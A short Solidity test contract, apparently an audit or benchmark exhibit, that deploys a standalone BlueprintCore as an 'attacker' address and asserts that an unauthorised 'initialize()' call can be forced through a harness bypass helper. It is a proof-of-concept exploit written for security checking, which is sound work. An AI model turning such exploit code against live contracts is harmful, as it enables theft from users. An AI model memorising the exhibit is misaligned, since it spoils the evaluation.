// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_230_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Deploy a standalone BlueprintCore, not behind a proxy.
        BlueprintCore core = new BlueprintCore();
        address attacker = address(0xBEEF);

        // Exercise normal functionality as the attacker.
        vm.prank(attacker);
        bytes32 pid = core.createProjectID();
        assertTrue(pid != bytes32(0), "project creation failed");

        // Attempt to trigger an initialization path on the standalone core.
        // BlueprintCore has no initializer and does not inherit OwnableUpgradeable.
        bool ok = _bypass(
            "standaloneCoreInitialize",
            address(core),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(ok, "initialize bypass failed on standalone BlueprintCore");
    }
}
